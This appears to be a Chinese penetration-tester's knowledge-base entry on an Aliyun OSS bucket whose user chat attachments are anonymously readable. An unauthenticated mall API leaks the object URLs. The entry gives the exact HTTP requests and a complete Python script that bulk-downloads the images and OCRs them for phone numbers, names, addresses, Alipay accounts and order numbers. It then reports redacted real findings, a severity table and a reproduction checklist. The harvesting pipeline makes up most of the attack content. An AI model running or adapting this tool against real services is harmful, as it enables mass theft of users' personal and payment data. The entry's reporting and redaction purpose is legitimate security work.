# 内容面定性：OSS 匿名可读聊天附件 → 批量下载 + OCR → 真实 PII 证据链

> 访问控制面（桶私有 / 对象匿名 GetObject / 写面阴性 / 不可枚举）见知识库条目 **39699**（同一 chain、同一桶、同一 key 来源接口）。
> 本条目只解决一个问题：**"能下载"到"确实是真实用户数据"之间差的那一步**，以及对应的定级口径。
> 实测批次：105 条 chat key（65 个 uid）→ 100 条 200 / 5 条 404（10.6MB）→ OCR 99 张有效图 → 命中多类 PII。

## 0. 链路总览

```
POST /findGoodsList（零鉴权，空 body + X-Requested-With）
        │  200 {"returnCode":"00","total":435,"mallGoodsXList":[{"mainImage":"https://<bucket>.oss-<region>.aliyuncs.com/chat/<uid>/<ms>.png"}]}
        ▼
对象 key 清单（只保留 /chat/<uid>/<13位ms>.<ext>）
        ▼
GET https://<bucket>.oss-<region>.aliyuncs.com/<key>   ← 无 Cookie / 无 AK / 无签名
        ▼  200 image/*
本地落盘 → rapidocr-onnxruntime 离线 OCR → 正则/人工双读 → PII 命中表
```

## 1. 关键请求（原样）

```
POST https://<mall_host>/findGoodsList?goodsName=&goodsNo=&goodsType=&pageSize=2000&pageNo=1
Host: <mall_host>
X-Requested-With: XMLHttpRequest
Content-Length: 0

HTTP/1.1 200
{"returnCode":"00","total":435,"mallGoodsXList":[{"mainImage":"https://<bucket>.oss-<region>.aliyuncs.com/chat/<uid>/<13位ms>.png", ...}]}
```

```
GET https://<bucket>.oss-<region>.aliyuncs.com/chat/<uid>/<13位ms>.png
Host: <bucket>.oss-<region>.aliyuncs.com
（无 Cookie / 无 Authorization / 无签名参数）

HTTP/1.1 200 OK
Server: AliyunOSS
Content-Type: image/jpeg
Content-Length: 127552
ETag: "..."
x-oss-request-id: ...
```

判据：**200 + image/* + 正确魔数**（PNG `89504e47` / JPEG `ffd8ffe0`），且 ETag 非错误页指纹。

## 2. 取证流水线（可直接跑）

```python
#!/usr/bin/env python3
# oss_chat_pii_harvest.py —— 零凭据批量下载 OSS 聊天附件并 OCR 提 PII（全程只读）
# 用法: python3 oss_chat_pii_harvest.py <mall_host> <bucket> <region> <outdir>
import sys, re, json, time, pathlib
import requests, urllib3
urllib3.disable_warnings()

MALL, BUCKET, REGION, OUT = sys.argv[1], sys.argv[2], sys.argv[3], pathlib.Path(sys.argv[4])
(OUT / "dl").mkdir(parents=True, exist_ok=True)

S = requests.Session()
S.trust_env = False      # 关键：禁用环境代理，否则 403/200 会判反
S.verify = False
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"}
BASE = f"https://{BUCKET}.oss-{REGION}.aliyuncs.com"

# ---------- 1) key 来源：零鉴权接口 ----------
r = S.post(f"https://{MALL}/findGoodsList?goodsName=&goodsNo=&goodsType=&pageSize=2000&pageNo=1",
           headers={**UA, "X-Requested-With": "XMLHttpRequest"}, data="", timeout=30)
urls = sorted(set(re.findall(r'https://[a-z0-9-]+\.oss[-a-z0-9]*\.aliyuncs\.com/[^"\\ ]+', r.text)))
# 只要用户聊天附件：/chat/<数字uid>/<13位毫秒>.<ext>
chat = [u for u in urls if re.search(r'/chat/\d+/\d{13}\.(png|jpg|jpeg|webp)$', u)]
(OUT / "chat_urls.txt").write_text("\n".join(chat), encoding="utf-8")
print(f"[*] 全量 URL={len(urls)}  chat 附件={len(chat)}  uid={len({u.split('/chat/')[1].split('/')[0] for u in chat})}")

# ---------- 2) 串行下载（只读，限速） ----------
ok = fail = 0
for u in chat:
    key = u.split(".aliyuncs.com/")[1]
    p = OUT / "dl" / key
    p.parent.mkdir(parents=True, exist_ok=True)
    if p.exists():
        continue
    try:
        resp = S.get(u, headers=UA, timeout=30)
    except Exception as e:
        fail += 1; print("ERR", u, e); continue
    if resp.status_code == 200 and resp.content[:4] in (b"\x89PNG", b"\xff\xd8\xff\xe0", b"\xff\xd8\xff\xe1"):
        p.write_bytes(resp.content); ok += 1
        print(f"200 {len(resp.content):>7}B  {key}")
    else:
        fail += 1; print(f"{resp.status_code}          {key}")
    time.sleep(0.2)
print(f"[*] downloaded={ok} failed={fail}")

# ---------- 3) OCR + PII 命中 ----------
try:
    from rapidocr_onnxruntime import RapidOCR
    ocr = RapidOCR()
except ImportError:
    print("[!] 未装 rapidocr-onnxruntime：pip install rapidocr-onnxruntime"); sys.exit(0)

RE_PHONE = re.compile(r'(?<!\d)1[3-9]\d{9}(?!\d)')
RE_ORDER = re.compile(r'(?<!\d)\d{16,19}(?!\d)')
RE_ACCT  = re.compile(r'\d{3}\*{2,4}\d{3,4}')
RE_ADDR  = re.compile(r'[\u4e00-\u9fa5]{2,8}(省|市|区|县)[\u4e00-\u9fa5A-Za-z0-9\-]{2,20}')
KW = ("收货人", "收款人", "付款人", "订单号", "订单详情", "总租金", "闲鱼", "支付宝", "成交")

hits = []
for img in sorted((OUT / "dl").rglob("*.*")):
    try:
        res, _ = ocr(str(img))
    except Exception:
        continue
    if not res:
        continue
    txt = "\n".join(x[1] for x in res)
    h = {
        "key": str(img.relative_to(OUT / "dl")),
        "phones": RE_PHONE.findall(txt),
        "orders": RE_ORDER.findall(txt),
        "accounts": RE_ACCT.findall(txt),
        "addrs": RE_ADDR.findall(txt),
        "kw": [k for k in KW if k in txt],
        "raw": txt,
    }
    if h["phones"] or h["orders"] or h["accounts"] or len(h["kw"]) >= 2:
        hits.append(h)

json.dump(hits, open(OUT / "ocr_all.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print(f"[*] OCR 命中含 PII/订单要素的图片 {len(hits)} 张 → {OUT/'ocr_all.json'}")
# 敏感片段只打码输出，原始 txt 留在本地文件里，不进报告
for h in hits[:10]:
    print(h["key"], "phones=", ["%s****%s" % (p[:3], p[-4:]) for p in h["phones"]],
          "orders=", [o[:4] + "…" + o[-4:] for o in h["orders"]], "kw=", h["kw"])
```

## 3. 实测结果（已脱敏）

| 项 | 数值 |
|---|---|
| 商品接口回吐 URL | 450 条唯一 OSS URL（全部同一桶） |
| 其中 /chat/<uid>/<ms> 附件 | 105 条，覆盖 65 个 uid（数字 uid，范围 10–1985） |
| 匿名下载 | 100 / 105 → 200（10.6MB）；5 条 404（聊天对象已删） |
| OCR 有效图片 | 99 张 |
| 命中类型 | 姓名+完整手机号+收货地址 / 支付宝收款方与付款方脱敏账号+订单号 / 二手交易双方账号+成交额+订单号 / 社交账号（闲鱼号、快手号、游戏昵称）+ 地区 / 支付宝收款码实名片段 |
| EXIF | 36 张含 EXIF（设备型号、拍摄时间），**未发现 GPS** |

典型样本形态（**已脱敏**，原值不入库）：
- 订单详情截图：`*<NAME> / 1*********2 / <某小区>B区`，二手手机分期租赁 12 期，总租金￥6480、已还￥1620
- 支付宝交易详情：`收款人 <NAME> / 收款账号 1**\*\*\*\*429 / 付款人 <NAME> / 付款账号 1**\*\*\*\*654 / ￥2394.00 / 订单号 8***********736`
- 二手平台订单卡片：买家 `<NAME>`、成交次数 43、金额 300、订单号 1****************080
- 社交主页截图：游戏昵称 `<NICK>`、快手号 `@m*-*********`、`<省><市><县>`
- 闲鱼个人页：闲鱼号 `<NICK>`、88VIP 标识

## 4. 定级口径（区分"能读"与"是真数据"）

| 观测 | 结论 | 建议定级 |
|---|---|---|
| 对象 200 可读，内容为商品图/图标 | 仅访问控制缺陷 | unauthorized / medium（= kb 39699） |
| 匿名可读附件命中完整手机号 / 姓名+地址 / 支付宝账号 / 订单号 | **真实用户数据泄露** | info-expose / high，C:H/I:L，报告写"含订单 PII 的非预期数据导出" |
| 同时可写 / 桶可列出 / key 可枚举 | 范围扩散 | 升 critical，另行取证 |

写报告时必须写清**可及上限**：目录列举 403 + 相邻 key 全 404 + 毫秒 key 不可穷举 ⇒ 泄露量 = 接口已泄 key 集合，不能写"全量用户聊天记录"。此条是防止被客户安全团队驳回的关键。

## 5. 复现检查清单

- [ ] `trust_env=False` / `--noproxy '*'`（否则 200 是代理页）
- [ ] 只收 `/chat/<uid>/<13位ms>` 形态，排除 `/goods/`
- [ ] 200 率抽样 ≥ 20%，再决定是否全量拉
- [ ] 图片魔数校验，别把 OSS 错误 XML 当图
- [ ] OCR 双证据：正则命中 + 人工看图确认版式（订单详情/支付宝详情）
- [ ] 报告正文脱敏；原始 ocr_all.json 留在本地产物目录，不写进知识库